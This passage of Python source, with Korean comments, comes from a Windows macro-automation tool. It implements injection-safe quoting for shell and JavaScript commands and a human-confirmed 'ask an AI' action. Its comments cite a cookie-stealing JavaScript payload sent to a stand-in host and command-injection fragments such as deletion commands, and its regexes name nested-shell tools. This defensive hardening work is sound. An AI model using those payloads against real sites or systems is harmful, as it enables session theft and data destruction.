               "새 파일이 아직 도착하지 않았거나 오늘은 파일이 없을 수 있습니다. 내려받은 파일이면 🌐 웹페이지의 📥 파일 받기 대기를 사용하세요")
        self._note_run_issue("warn", "stale_newest_file", why, action=action)
        if self.update_status:
            self.update_status(f"⚠️ {why}")

    def _list_folder(self, path, action):
        """폴더 목록을 **줄바꿈으로 나눈 글자**로. 목록에 새 변수 종류를 만들지 않는
        이유는 나누기(text_edit op=split)와 같다."""
        import fnmatch
        import os

        # 이름은 `pattern`이 아니라 `name_pattern`이다. 텍스트 가공의 `pattern`은
        # 정규식이고 이쪽은 `*.txt` 같은 파일 이름 무늬라, 같은 이름을 쓰면 액션을
        # 고칠 때 한쪽 검사가 다른 쪽에 걸린다(실제로 그렇게 만들었다가 되돌렸다).
        pattern = self._expand_placeholders(action.get("name_pattern") or "").strip() or "*"
        kind = action.get("list_kind") or "files"      # files | folders | both | newest
        full_path = bool(action.get("full_path"))

        def wanted(name):
            return fnmatch.fnmatch(name, pattern) and (
                not name.startswith(self.OFFICE_LOCK_PREFIX) or pattern.startswith(self.OFFICE_LOCK_PREFIX))
        if kind == "newest":
            # 가장 최근에 바뀐 파일 하나의 전체 경로(4차 점검 A9) - "오늘 받은 보고서 열기". 받는 중인 파일은 뺀다.
            best = None
            for root, _folders, files in os.walk(path):
                for name in files:
                    if (not wanted(name) or name.lower().endswith(self.DOWNLOAD_PARTIAL_SUFFIXES)
                            or name.lower() in self.WINDOWS_FOLDER_FILES):
                        continue
                    full = os.path.join(root, name)
                    try:
                        mtime = os.path.getmtime(full)
                    except OSError:
                        continue
                    if best is None or mtime > best[0]:
                        best = (mtime, full)
                if not action.get("recursive"):
                    break
            if best:
                self._warn_if_newest_is_old(best, action)
            return [best[1]] if best else []
        found = []
        for root, folders, files in os.walk(path):
            names = []
            if kind in ("files", "both"):
                names += files
            if kind in ("folders", "both"):
                names += folders
            for name in sorted(names):
                if wanted(name):
                    found.append(os.path.join(root, name) if full_path else name)
            if not action.get("recursive"):
                break   # os.walk의 첫 묶음이 곧 "이 폴더 바로 아래"다
        return found

    # ── 🖥 명령 실행 ──────────────────────────────────────────────────
    #
    # ▶️ 프로그램 실행(_launch_program)과 **일부러 다른 액션이다.** 그쪽은 켜기만 하고
    # 안 기다리며 결과도 안 본다. 이쪽은 반대로 **끝날 때까지 기다렸다가 화면에 찍힌
    # 글자와 종료 코드를 변수에 담는다** - 그게 이 액션의 존재 이유다. 결과를 못 받으면
    # 명령을 던지는 것만으로는 자동화가 이어지지 않는다.
    #
    # 기다리는 액션이라 **매달릴 위험이 있다.** 그래서 셋을 함께 둔다:
    #   - 반드시 제한 시간이 있다(무제한 없음)
    #   - 기다리는 동안 0.05초마다 F10(정지)을 확인한다
    #   - 정지하거나 시간이 다 되면 프로세스 트리를 통째로 정리한다
    COMMAND_MAX_OUTPUT = 1024 * 1024
    COMMAND_POLL = 0.05
    COMMAND_SHELLS = command_shells.NAMES          # 실행 모양·찾기는 command_shells 한 곳에

    # 명령 안 `${…}` 자리의 따옴표 규칙. PowerShell은 굽은 따옴표(‘ ’ ‚ ‛ / “ ” „)도 따옴표로 친다 -
    # 그걸 빼면 값에 든 ’ 하나로 따옴표가 닫혀 뒤가 명령이 된다.
    _PS_SINGLE_QUOTES = "'\u2018\u2019\u201a\u201b"
    _PS_DOUBLE_QUOTES = '"\u201c\u201d\u201e'
    _NUMBER_TEXT = re.compile(r"^-?\d+(\.\d+)?$")
    _CMD_SPECIAL = re.compile(r'[\s&|<>^"()%!,;=]')
    # 명령 안에서 셸을 또 부르는 자리 - 바깥 셸 규칙으로 감싸도 안쪽 셸이 값을 다시 명령으로 읽는다(6차 디버깅 D4).
    _NESTED_SHELL = re.compile(r"(?i)(?:^|[\s;&|(])(?:cmd(?:\.exe)?\s+/[ck]|call\s|iex\s|invoke-expression\s|"
                               r"(?:powershell|pwsh)(?:\.exe)?\s+(?:-\w+\s+)*-(?:c|command|enc\w*)\s)")
    _BASH_REREADS = re.compile(r"<<|\$'|\$\(|`|\b(?:eval|ssh|xargs|source)\s|\b(?:ba|z|da)?sh\s+(?:-\w+\s+)*-\w*c\b|"
                               r"\b(?:python\S*|node|perl|ruby)\s+(?:-\w+\s+)*-[ce]\b")
    _PLAIN_COMMAND_VALUE = re.compile(r"^[\w .,:/\\+-]*$")

    class CommandValueRefused(ValueError):
        """명령에 넣을 수 없는 값(cmd의 줄바꿈 등)."""

    def _command_contexts(self, text, shell):
        """명령 글에서 `${…}` 자리마다 그 자리가 따옴표 안인가: [(match, None | "'" | '"' | "#")] ("#"는 주석 안).
        자리표시 자체는 따옴표 판단에 끼지 않는다(값을 넣기 전의 글로 판단한다).
        주석을 건너뛰지 않으면 `# don't`의 작은따옴표 하나로 뒤가 모두 '따옴표 안'이 되어, 값이 감싸지지 않고 그대로
        명령이 된다(2026-12-22 실제 셸로 확인)."""
        found = []
        state = None
        i, n = 0, len(text)
        while i < n:
            match = PLACEHOLDER_RE.match(text, i)
            if match:
                found.append((match, "#" if state == "<#" else state))
                i = match.end()
                continue
            ch = text[i]
            if state == "#":                    # 한 줄 주석
                if ch in "\r\n":
                    state = None
                i += 1
                continue
            if state == "<#":                   # PowerShell 여러 줄 주석
                if text.startswith("#>", i):
                    state = None
                    i += 1
                i += 1
                continue
            if state is None and shell != "cmd":
                if shell != "bash" and text.startswith("<#", i):
                    state = "<#"
                    i += 2
                    continue
                if ch == "#" and (not i or text[i - 1] in " \t\r\n;&|()"):
                    state = "#"
                    i += 1
                    continue
            if shell == "bash":
                if ch == "\\" and state != "'":
                    i += 2                      # 역슬래시는 다음 글자를 글자로 만든다(작은따옴표 안만 빼고)
                    continue
                if state is None and ch in "'\"":
                    state = ch
                elif ch == state:
                    state = None
            elif shell in command_shells.POWERSHELL_FAMILY:
                if ch == "`" and state != "'":
                    i += 2                      # 백틱은 다음 글자를 글자로 만든다
                    continue
                if state is None:
                    if ch in self._PS_SINGLE_QUOTES:
                        state = "'"
                    elif ch in self._PS_DOUBLE_QUOTES:
                        state = '"'
                elif ch in (self._PS_SINGLE_QUOTES if state == "'" else self._PS_DOUBLE_QUOTES):
                    if i + 1 < n and text[i + 1] in (self._PS_SINGLE_QUOTES if state == "'"
                                                     else self._PS_DOUBLE_QUOTES):
                        i += 2                  # '' · "" 는 따옴표 안의 따옴표 글자
                        continue
                    state = None
            else:
                if ch == "^" and state is None:
                    i += 2
                    continue
                if ch == '"':
                    state = None if state == '"' else '"'
            i += 1
        return found

    def _quote_command_value(self, value, shell, state):
        """넣을 값을 그 자리의 따옴표 규칙에 맞춰 감싼다 - 값이 **늘 글자 하나**로 들어가게."""
        if state == "#":
            return self._comment_value(value)
        if shell == "bash":
            if state == '"':
                return re.sub(r'([\\"$`])', r"\\\1", value)
            closed = value.replace("'", "'\\''")
            return closed if state == "'" else f"'{closed}'"
        if shell in command_shells.POWERSHELL_FAMILY:
            if state is None and self._NUMBER_TEXT.match(value):
                return value                    # 숫자는 그대로 - `${n} + 1`이 글자 이어 붙이기가 되지 않게
            if state == '"':
                out = []
                for ch in value:
                    if ch in "`$" or ch in self._PS_DOUBLE_QUOTES:
                        out.append("`")
                    out.append(ch)
                return "".join(out)
            doubled = "".join(ch * 2 if ch in self._PS_SINGLE_QUOTES else ch for ch in value)
            return doubled if state == "'" else f"'{doubled}'"
        if "\r" in value or "\n" in value:
            raise self.CommandValueRefused(
                "줄바꿈이 든 값은 cmd 명령에 추가할 수 없습니다 - 이 액션의 셸을 PowerShell로 변경하세요")
        if state == '"':
            return value.replace('"', '""')
        if value and not self._CMD_SPECIAL.search(value) and value[0] not in "/-":
            return value                        # 특수 문자가 없으면 그대로 - echo 같은 결과가 바뀌지 않게
        return '"' + value.replace('"', '""') + '"'

    @staticmethod
    def _comment_value(value):
        """주석 안에 넣을 값 - 줄을 바꾸거나 주석을 닫아 밖으로 나가지 못하게."""
        return re.sub(r"[\r\n\u2028\u2029]+", " ", value).replace("#>", "# >").replace("*/", "* /")

    # 여기 뒤에 오는 `/`는 나누기가 아니라 정규식의 시작이다(그 안의 따옴표는 따옴표가 아니다).
    _JS_REGEX = re.compile(r"/(?![*/])(?:\\.|\[(?:\\.|[^\]\\\n])*\]|[^/\\\[\n])+/")
    _JS_BEFORE_REGEX = re.compile(r"(?:^|[(,=:\[!&|?{};+\-*%~^<>\n]|\b(?:return|typeof|case|in|of|do|else|void|delete))\s*$")

    def _expand_js(self, text, label=""):
        """웹 '스크립트 실행' 전용 펼치기. `${변수}` 값은 **그 자리에 맞는 JS 글자**로 넣는다.

        예전엔 글자 그대로 끼워 넣어, 웹·화면에서 읽은 상품명에 `';fetch('//x?'+document.cookie);'`가
        들어 있으면 로그인해 둔 사이트 안에서 그 코드가 돌았다(명령 실행에서 고친 것과 같은 구멍).
          - '…'·"…" 안: 그 따옴표에 맞게 이스케이프(줄바꿈·역슬래시 포함)
          - `…` 안: 백틱과 `${`까지 이스케이프
          - 따옴표 밖: 숫자면 숫자 그대로, 아니면 "…" 문자열 리터럴(코드가 되지 않는다)
          - 주석 안: 줄바꿈과 주석 닫기를 뺀 글자. 주석·정규식 속 따옴표는 따옴표로 세지 않는다
        값을 찾는 규칙은 _expand_placeholders와 같다 - 자리 하나씩 그 함수로 푼다."""
        text = "" if text is None else str(text)
        if "${" not in text:
            return text
        starts = {m.start(): m for m in PLACEHOLDER_RE.finditer(text)}
        out, i, quote = [], 0, None
        while i < len(text):
            match = starts.get(i)
            if match is not None:
                raw = match.group(0)
                value = self._expand_placeholders(raw, label=label)
                out.append(raw if value == raw else self._comment_value(value) if quote in ("//", "/*")
                           else self._js_value(value, quote))
                i = match.end()
                continue
            ch = text[i]
            if quote == "//" or quote == "/*":
                size = 1
                if quote == "//":
                    quote = None if ch in "\r\n\u2028\u2029" else quote
                elif text.startswith("*/", i):
                    quote, size = None, 2
                out.append(text[i:i + size])
                i += size
                continue
            if not quote and ch == "/":
                if text[i:i + 2] in ("//", "/*"):
                    quote = text[i:i + 2]
                    out.append(quote)
                    i += 2
                    continue
                regex = self._JS_REGEX.match(text, i)
                if regex and "${" not in regex.group(0) and self._JS_BEFORE_REGEX.search(text[max(0, i - 40):i]):
                    out.append(regex.group(0))
                    i = regex.end()
                    continue
            if quote:
                if ch == "\\" and i + 1 < len(text):
                    out.append(text[i:i + 2])
                    i += 2
                    continue
                if ch == quote:
                    quote = None
            elif ch in "'\"`":
                quote = ch
            out.append(ch)
            i += 1
        return "".join(out)

    @staticmethod
    def _js_value(value, quote):
        import json as _json
        text = str(value)
        if quote is None:
            if re.fullmatch(r"-?(?:\d+(?:\.\d*)?|\.\d+)", text.strip()):
                return text.strip()
            literal = _json.dumps(text, ensure_ascii=False)
        else:
            literal = _json.dumps(text, ensure_ascii=False)[1:-1]
            if quote == "'":
                literal = literal.replace("'", "\\'")
            elif quote == "`":
                literal = literal.replace("`", "\\`").replace("${", "\\${")
        # JS 문자열 안에서 줄바꿈으로 읽히는 두 글자(JSON은 그대로 둔다)
        return literal.replace("\u2028", "\\u2028").replace("\u2029", "\\u2029")

    def _expand_command(self, text, shell, label):
        """명령 실행 전용 펼치기. `${변수}`·`${비밀:이름}`·비밀 입력의 값은 그 자리의 따옴표 규칙에 맞춰
        감싸 넣는다. 화면·웹·파일에서 읽은 글자나 AI의 답에 `& del …`·`; Remove-Item …`이 들어 있어도
        명령이 되지 않는다(예전엔 글자 그대로 끼워 넣어 그대로 실행됐다).
        값을 찾는 규칙은 _expand_placeholders와 같다 - 자리 하나씩 그 함수로 푼다."""
        text = "" if text is None else str(text)
        if "${" not in text:
            return text
        parts, last = [], 0
        # bash의 `<<글`·`$'…'` 안은 위 따옴표 규칙이 통하지 않고, eval·bash -c·ssh는 값을 다시 명령으로 읽는다.
        rereads = bool(self._NESTED_SHELL.search(text)) or (shell == "bash" and bool(self._BASH_REREADS.search(text)))
        for match, state in self._command_contexts(text, shell):
            parts.append(text[last:match.start()].replace(LITERAL_DOLLAR, "$"))
            raw = match.group(0)
            value = self._expand_placeholders(raw, label=label, secret_inputs=True)
            if value != raw and rereads and not self._PLAIN_COMMAND_VALUE.match(value):
                raise self.CommandValueRefused(
                    "이 명령은 다른 셸을 실행합니다(cmd /c 등). 특수 문자가 포함된 값은 입력할 수 없습니다 - "
                    "다른 셸을 실행하지 않도록 수정하세요.")
            parts.append(raw if value == raw else self._quote_command_value(value, shell, state))
            last = match.end()
        parts.append(text[last:].replace(LITERAL_DOLLAR, "$"))
        return "".join(parts)

    @staticmethod
    def _decode_console(raw):
        """명령 출력 바이트를 글자로.

        한글 Windows의 콘솔은 기본이 cp949지만 요즘 도구는 UTF-8로 내보내는 것이 많아,
        하나로 고정하면 한쪽이 반드시 깨진다. UTF-8을 먼저 시도하고 안 되면 cp949로
        간다 - 순서가 반대면 UTF-8 한글이 cp949로도 "읽히긴 해서" 깨진 채 통과한다."""
        if isinstance(raw, str):
            return raw
        # 두 번째는 이 PC 콘솔의 코드표(한국어 cp949, 일본어 cp932) - cp949로 고정하면 일본어 PC의 출력이 깨진 한글이 됐다.
        for encoding in ("utf-8", window_utils.legacy_encoding(oem=True), "mbcs"):
            try:
                return raw.decode(encoding)
            except (UnicodeDecodeError, LookupError):
                continue
        return raw.decode("utf-8", errors="replace")

    def _clear_command_result(self, action):
        """명령이 돌지 못한 채 다음 단계로 갈 때 - 지난번 결과를 이번 결과로 읽지 않게 비운다(종료 코드 -1 = 결과 없음)."""
        if self._on_error_retry or action.get("wait", True) is False:
            return
        for key, empty in (("output_var", ""), ("exit_code_var", -1.0)):
            name = str(action.get(key) or "").strip()
            if name:
                self.variables[name] = empty
                self._mark_variable_changed(name)

    def _run_command(self, action):
        import subprocess

        label = action.get("name") or "명령 실행"
        shell = action.get("shell") or "powershell"
        if shell not in self.COMMAND_SHELLS:
            self._step_failed(action, f"'{label}': 알 수 없는 셸입니다: {shell}",
                                 ValueError(shell), once_key=f"cmd_shell:{shell}")
            return

        try:
            command = self._expand_command(action.get("command") or "", shell, label)
            working_dir = self._expand_placeholders(
                action.get("working_dir") or "", label=label).strip() or None
        except self.CommandValueRefused as exc:
            self._log_and_notify(f"'{label}': 명령을 실행하지 않았습니다", exc,
                                 once_key=f"cmd_value:{label}")
            on_error = self._on_error_choice(action, f"명령에 입력할 값을 사용할 수 없습니다. {exc}")
            self._record_failure("command_value_refused", f"'{label}': {exc}",
                                 detail=str(exc), outcome=self.ON_ERROR_OUTCOME[on_error], action=action)
            self._after_on_error(on_error)
            self._clear_command_result(action)
            return
        except Exception as exc:
            self._step_failed(action, self._unfilled_message(label, exc), exc,
                                 once_key=f"cmd_secret:{label}")
            self._clear_command_result(action)
            return
        if not command.strip():
            self._step_failed(action, f"'{label}': 실행할 명령이 비어 있습니다",
                                 ValueError("command"), once_key=f"cmd_empty:{label}")
            return

        timeout = self._positive_or_default(action.get("timeout", 30.0), 30.0) * \
            unit_to_seconds_multiplier(action.get("timeout_unit", "s"))
        wait = action.get("wait", True)

        secret_used = self._uses_secret_input(action.get("command"))
        if self.update_status:
            # 보여 줄 명령은 비밀(보관함·비밀 입력)을 펼치지 않은 글이다.
            display = self._expand_placeholders(action.get("command") or "", label=label, allow_secrets=False)
            shown = shown_text(display)
            self.update_status(f"🖥 명령 실행: {shown}")

        try:
            arguments, feed = command_shells.launch(shell, command)
            process = subprocess.Popen(
                arguments,
                cwd=working_dir or None,
                stdout=subprocess.PIPE if wait else subprocess.DEVNULL,
                # 화면에 찍히는 것을 그대로 담는다 - 터미널에서 보는 것과 같아야
                # 사용자가 "왜 결과가 다르지"로 헤매지 않는다. 성공/실패 구분은
                # 종료 코드가 한다.
                stderr=subprocess.STDOUT if wait else subprocess.DEVNULL,
                # 뭔가 입력을 기다리며 매달리지 않게(명령 글을 넣을 때도 넣고 바로 닫는다)
                stdin=subprocess.DEVNULL if feed is None else subprocess.PIPE,
                creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
            )
            if feed is not None:
                threading.Thread(target=self._feed_command, args=(process, feed), daemon=True,
                                 name="ornel-cmd-in").start()
        except Exception as exc:
            if secret_used:
                exc = self._secret_safe_error(exc)
            self._log_and_notify(f"'{label}': 명령을 시작하지 못했습니다", exc,
                                 once_key=f"cmd_start:{label}")
            # 시작도 못 한 것도 실패다 - '실패하면 멈추기'인데 다음 단계로 넘어가지 않게(셸이 없음·폴더 없음·너무 긴 명령).
            on_error = self._on_error_choice(action, f"명령을 시작하지 못했습니다. {exc}")
            self._record_failure("command_start_failed",
                                 f"'{label}': 명령을 시작하지 못했습니다.",
                                 detail=str(exc), outcome=self.ON_ERROR_OUTCOME[on_error], action=action)
            self._after_on_error(on_error)
            self._clear_command_result(action)
            return

        if not wait:
            # 안 기다리기로 했으면 여기서 끝이다. 출력도 종료 코드도 없다 -
            # 그걸 원하면 ▶️ 프로그램 실행과 다를 바가 없어지므로 화면에서도
            # "결과를 받지 않습니다"라고 분명히 말해 둔다.
            return

        output, exit_code, timed_out, stopped = self._await_command(process, timeout, label)
        if stopped:
            # 사용자가 F10으로 세운 것이다. 도중에 끊긴 결과를 "실패"로 남기면 알림이
            # 나가고 실패 기록도 쌓인다 - 자기가 세워 놓고 고장 났다는 소리를 듣게 된다.
            return
        self._store_command_result(action, label, output, exit_code, timed_out)

    # ---------------------------------------------------------------- 🤖 AI에게 일 시키기(ai_task)
    AI_TASK_PROVIDERS = ("claude_cli", "codex_cli")
    AI_TASK_SEND, AI_TASK_STOP = "전송", "정지"
    AI_TASK_TIMEOUT_DEFAULT = 1800.0
    AI_TASK_SHOWN = 1500             # 확인 창에 보일 글 길이(넘치면 남은 글자 수를 적는다)
    _SECRET_REF = re.compile(r"\$\{\s*" + re.escape(SECRET_PREFIX))

    def _run_ai_task(self, action):
        """🤖 AI에게 일 시키기 - 적힌 글을 창 없는 Claude Code·Codex에게 **새 대화로** 보내고 끝날 때까지 기다린다.

        - 보내는 글은 PC 밖(AI 회사)으로 나간다: **실행할 때마다** 사람에게 글을 보이고 묻는다. 물을 사람이 없는
          실행이면 보내지 않고 멈춘다. 휴대폰(텔레그램)으로는 멈추기만 고를 수 있다 - 보낼 글은 PC 화면에서 보고 정한다.
        - 비밀 입력·저장 보안 키(${비밀:…})는 글에 넣지 않는다 - 밖으로 나간다.
        - AI의 권한은 예약 이어가기와 같게 좁힌다(headless_judge.task_args): 읽기만, 또는 그 폴더 안 파일 고치기.
        - 실패(쓸 수 없음·시간 초과·한도·AI 오류)하면 매크로를 멈춘다 - 반쯤 된 일 위에서 다음 단계가 돌지 않게.
        - 정지(F10)하면 돌던 AI를 나무째 끝낸다. 이미 한 일은 되돌리지 않는다.
        - 보낸 뒤로는 AI가 이번 실행의 길을 정한 것으로 본다(_ai_steered) - 무엇을 바꿨는지 매크로는 모르니
          뒤의 되돌릴 수 없는 액션은 사람이 확인한다."""
        label = action.get("name") or "AI에게 작업 요청"
        provider = str(action.get("provider") or "")
        who = judgment.EXECUTOR_LABELS.get(provider, "AI")

        def stop(kind, why, detail=None):
            if self.update_status:
                self.update_status(f"⛔ '{label}': {why}")
            self._record_failure(kind, f"'{label}': {why}", detail=detail, outcome="매크로 정지", action=action)
            self.is_running = False
            raise MacroTriggerException()

        if provider not in self.AI_TASK_PROVIDERS:
            stop("ai_task_setting", f"작업을 요청할 AI가 올바르지 않습니다({provider or '없음'}).")
        raw = str(action.get("prompt") or "")
        if self._SECRET_REF.search(raw) or self._uses_secret_input(raw):
            stop("ai_task_secret", "저장한 보안 키는 AI에게 전송하지 않습니다. 글에서 비밀 입력·저장한 보안 키를 제외하세요.")
        try:
            text = self._expand_placeholders(raw, label=label, allow_secrets=False).strip()
            folder = self._expand_placeholders(action.get("working_dir") or "", label=label,
                                               allow_secrets=False).strip()
        except Exception as exc:
            stop("ai_task_setting", "전송할 프롬프트를 만들지 못했습니다.", str(exc))
        if not text:
            stop("ai_task_setting", "AI에게 전송할 프롬프트가 비어 있습니다.")
        if not folder or not os.path.isdir(folder):
            stop("ai_task_folder", f"작업 폴더를 찾지 못했습니다: {folder or '없음'}")
        runner = self.ai_task_runner
        if runner is None or not self._cli_judgment_ready(provider):
            stop("ai_task_unavailable", f"{who}을(를) 지금 사용할 수 없습니다. ⚙️ 설정 → AI 연결 → 창 없이 질문에서 켜고 "
                                        "설치·로그인 상태를 확인하세요.")
        until = self._cli_judgment_limited(provider)
        if until:
            stop("ai_task_quota", f"{who}의 사용 한도로 {time.strftime('%H:%M', time.localtime(until))}까지 전송할 수 없습니다.")

        # 📤 보내기 전에 사람에게 - 실행할 때마다.
        allow_edits = action.get("allow_edits") is True
        if self.human_judgment_callback is None:
            stop("ai_task_no_human", f"{who}에게 전송할 프롬프트를 확인할 사람이 없어 전송하지 않았습니다.")
        shown = shown_text(text, self.AI_TASK_SHOWN)
        mode = "그 폴더 안 파일을 수정할 수 있음" if allow_edits else "읽기만"
        prompt = (f"🤖 {who}에게 이 글을 전송할까요? 글은 AI 회사로 갑니다. 폴더: {folder} · 권한: {mode}\n\n{shown}")
        if self.update_status:
            self.update_status(f"⏸ '{label}': {who}에게 전송할 프롬프트를 확인해 주세요")
        cond = {"name": f"AI에게 전송: {label}", "agent_prompt": prompt, "agent_checkpoint_id": f"ai_task:{label}",
                "agent_executors": ["human"], "remote_exclude": [self.AI_TASK_SEND]}
        res = self._request_judgment(cond, 0.0, internal_output={
            "type": "choice", "options": [self.AI_TASK_SEND, self.AI_TASK_STOP]})
        if res is None:
            self.is_running = False
            raise MacroTriggerException()     # 사용자가 세웠다
        if res["status"] != "decided":
            stop("ai_task_not_confirmed", "전송할지 확인을 받지 못해 전송하지 않았습니다.")
        if res["value"] != self.AI_TASK_SEND:
            stop("ai_task_declined", "사용자가 전송하지 않기로 선택해 정지합니다.")
        allowed = self._ai_call_allowed()
        if allowed is None:
            self.is_running = False
            raise MacroTriggerException()
        if allowed is False:
            stop("ai_task_cap", "RUNNIVE의 AI 질문 상한에 도달해 전송하지 않았습니다.")

        timeout = self._positive_or_default(action.get("timeout", self.AI_TASK_TIMEOUT_DEFAULT),
                                            self.AI_TASK_TIMEOUT_DEFAULT) * \
            unit_to_seconds_multiplier(action.get("timeout_unit", "s"))
        try:
            run = runner(provider, folder, text, allow_edits, timeout)
        except Exception as exc:
            stop("ai_task_failed", f"{who}을(를) 부르지 못했습니다.", str(exc))
        self._ai_steered = {"what": label, "by": who}
        if self.update_status:
            self.update_status(f"🤖 '{label}': {who}에게 작업을 요청했습니다 - 끝날 때까지 대기합니다")
        started = self._now()
        while not run.done.wait(0.25):
            try:
                self._check_global_duration()
            except BaseException:
                run.cancel()
                raise
            if not self.is_running:
                run.cancel()          # 사용자가 세웠다 - 실패로 남기지 않는다
                return
            if self._now() - started > timeout + 5:
                run.cancel()
                stop("ai_task_timeout", f"{timeout:g}초 안에 끝나지 않아 종료했습니다.")
        if not self.is_running:
            return
        if run.error is not None:
            stop("ai_task_failed", f"{who}이(가) 작업을 완료하지 못했습니다.", getattr(run.error, "message", str(run.error)))
        answer = str(run.answer or "").strip()
        into = str(action.get("output_var") or "").strip()
        if into:
            self.variables[into] = answer
            self._mark_variable_changed(into)
        if self.update_status:
            head = answer.splitlines()[0] if answer else ""
            head = shown_text(head)
            self.update_status(f"✓ '{label}': {who}이(가) 일을 마쳤습니다{(' — ' + head) if head else ''}")

    @staticmethod
    def _feed_command(process, text):
        """명령 글을 셸의 표준 입력에 넣고 닫는다. 셸이 먼저 끝났으면 넣을 곳이 없을 뿐이다."""
        try:
            with process.stdin as pipe:
                pipe.write(text.encode("utf-8"))
        except OSError:
            pass

    def _await_command(self, process, timeout, label):
        """끝날 때까지 기다린다. (출력, 종료 코드, 시간초과인가, 사용자가 세웠는가)를 돌려준다.

        **F10을 놓치지 않고, 출력이 길어도 막히지 않는다.**

        두 가지를 동시에 지켜야 해서 모양이 이렇다.

        - communicate()로 통째로 기다리면 그동안 실행 스레드가 잠겨서 정지가 안 먹는다.
          그래서 짧게 끊어 확인한다.
        - 그렇다고 **끝난 뒤에 몰아서 읽으면 안 된다.** 파이프 버퍼(윈도우에서 약 64KB)가
          차는 순간 대상 프로그램이 write에서 멈춰 서고, 그러면 영원히 끝나지 않아
          제한 시간에 강제 종료된다. 파일 목록 몇천 줄이면 바로 닿는 크기라, 멀쩡한
          명령이 "시간 초과"로 실패하고 출력도 4KB만 남았다(실측).

        그래서 **읽는 일은 별도 스레드가 계속** 하고, 이 함수는 끝났는지만 지켜본다.
        """
        chunks = []
        collected = [0]

        def _drain():
            stream = process.stdout
            if stream is None:
                return
            try:
                while True:
                    # read()가 아니라 read1() - 버퍼가 다 찰 때까지 기다리지 않고
                    # 온 만큼 바로 가져와야 대상이 막히지 않는다.
                    block = stream.read1(65536)
                    if not block:
                        break
                    # 한도를 넘으면 담지는 않되 **읽기는 계속한다.** 여기서 멈추면
                    # 파이프가 다시 차서 애초에 피하려던 교착이 그대로 돌아온다.
                    if collected[0] <= self.COMMAND_MAX_OUTPUT:
                        chunks.append(block)
                        collected[0] += len(block)
            except Exception:
                pass

        reader = threading.Thread(target=_drain, daemon=True, name="ornel-cmd-out")
        reader.start()

        deadline = self._now() + timeout
        stopped = False
        while process.poll() is None:
            # **전체 실행 제한시간과 일시중지도 여기서 듣는다.** 예전엔 이 루프가 이
            # 검사를 안 해서, "전체 30분"으로 걸어둔 매크로가 제한시간이 지난 뒤에도
            # 명령 자신의 제한시간(기본 30초, 길게는 몇 분)만큼 더 돌았다. 밤새 돌리는
            # 사람에게 전체 제한시간은 마지막 안전망인데 그게 뚫려 있었다.
            # 형제인 프로세스 대기(_wait_for_process_exit)는 이미 이걸 부르고 있었다.
            #
            # 제한시간에 걸리면 예외로 빠져나가므로, 그 전에 띄워둔 프로세스를 반드시
            # 정리한다 - 안 그러면 매크로는 끝났는데 명령만 계속 도는 상태가 남는다.
            try:
                self._check_global_duration()
            except BaseException:
                self._kill_process_tree(process, label)
                raise
            if not self.is_running:
                stopped = True
                break
            if self._now() >= deadline:
                break
            time.sleep(self.COMMAND_POLL)

        still_running = process.poll() is None
        # **사용자가 세운 것은 시간 초과가 아니다.** 예전엔 둘을 한 덩어리로 봐서, F10을
        # 누른 것만으로 "제한 시간 안에 끝나지 않았습니다" 알림이 디스코드·텔레그램까지
        # 나가고 실패 기록에도 시간 초과로 남았다 - 그 기록은 AI 수리가 읽는 자리라,
        # 있지도 않은 고장을 고치려 든다.
        timed_out = still_running and not stopped
        if still_running:
            self._kill_process_tree(process, label)

        # 프로세스가 끝나면 파이프가 닫히고 읽기 스레드도 스스로 빠져나온다.
        # 그래도 안 끝나면(자식이 파이프를 물고 있는 경우) 매달리지 않고 그냥 간다.
        reader.join(2.0)
        raw = b"".join(chunks)
        if process.stdout:
            try:
                process.stdout.close()
            except Exception:
                pass

        output = self._decode_console(raw)
        if len(output) > self.COMMAND_MAX_OUTPUT:
            # 잘랐다는 것을 값 안에 남긴다. 조용히 자르면 뒷부분이 없는 줄 모르고
            # 결과를 믿게 된다.
            output = output[:self.COMMAND_MAX_OUTPUT] + "\n(결과가 너무 길어 여기까지만 저장했습니다)"
        exit_code = process.returncode
        # 줄바꿈은 \n 하나로 - 줄로 나눌 때 조각 끝에 보이지 않는 \r이 남아 파일 이름이나 비교가 틀렸다(2027-01-02).
        return output.replace("\r\n", "\n").strip(), exit_code, timed_out, stopped

    def _kill_process_tree(self, process, label):
        """자식까지 함께 끝낸다. process.kill()은 셸만 죽이고, 셸이 띄운 진짜 명령은
        살아남아 계속 돈다(powershell -Command에서 실제로 그렇다)."""
        import subprocess
        try:
            # stdin을 비워 두면 콘솔 없이 뜬 앱에서 핸들 물려주기가 실패하고(WinError 6/50), 아래 except가
            # 그것을 삼켜 멈춘 줄 아는 명령이 뒤에서 계속 돈다. 그래서 명시한다.
            subprocess.run(["taskkill", "/F", "/T", "/PID", str(process.pid)],
                           capture_output=True, stdin=subprocess.DEVNULL,
                           creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
                           timeout=5)
        except Exception:
            try:
                process.kill()
            except Exception as exc:
                self._log_and_notify(f"'{label}': 명령을 종료하지 못했습니다", exc,
                                     once_key=f"cmd_kill:{label}")

    def _store_command_result(self, action, label, output, exit_code, timed_out):
        output_var = str(action.get("output_var") or "").strip()
        code_var = str(action.get("exit_code_var") or "").strip()
        if output_var:
            self.variables[output_var] = output
            self._mark_variable_changed(output_var)
        if code_var:
            # 숫자로 담는다 - "종료 코드가 0이 아니면"을 조건으로 바로 걸 수 있어야 한다.
            self.variables[code_var] = float(-1 if exit_code is None else exit_code)
            self._mark_variable_changed(code_var)

        if timed_out:
            self._log_and_notify(
                f"'{label}': 명령이 제한 시간 안에 끝나지 않아 강제로 종료했습니다",
                TimeoutError(label), once_key=f"cmd_timeout:{label}")
        failed = timed_out or (exit_code not in (0, None))
        if self.update_status:
            head = output.splitlines()[0] if output else ""
            head = shown_text(head)
            tail = f" — {head}" if head else ""
            self.update_status(
                f"🖥 '{label}' {'실패' if failed else '완료'}"
                f" (종료 코드 {exit_code if exit_code is not None else '?'}){tail}")

        if not failed:
            return
        on_error = self._on_error_choice(
            action, "명령이 실패했습니다" + (" (제한 시간 초과)." if timed_out else f" (종료 코드 {exit_code})."))
        self._record_failure(
            "command_failed",
            f"'{label}': 명령이 실패했습니다"
            + (" (제한 시간 초과)." if timed_out else f" (종료 코드 {exit_code})."),
            detail=output[:2000] or "출력이 없습니다.",
            outcome=self.ON_ERROR_OUTCOME[on_error],
            action=action, mark=[label, "timeout" if timed_out else "exit_code"])
        self._after_on_error(on_error)

    @staticmethod
    def _set_clipboard_text(text, attempts=4, sensitive=False, private=False):
        """Put Unicode text on the Windows clipboard without another dependency.

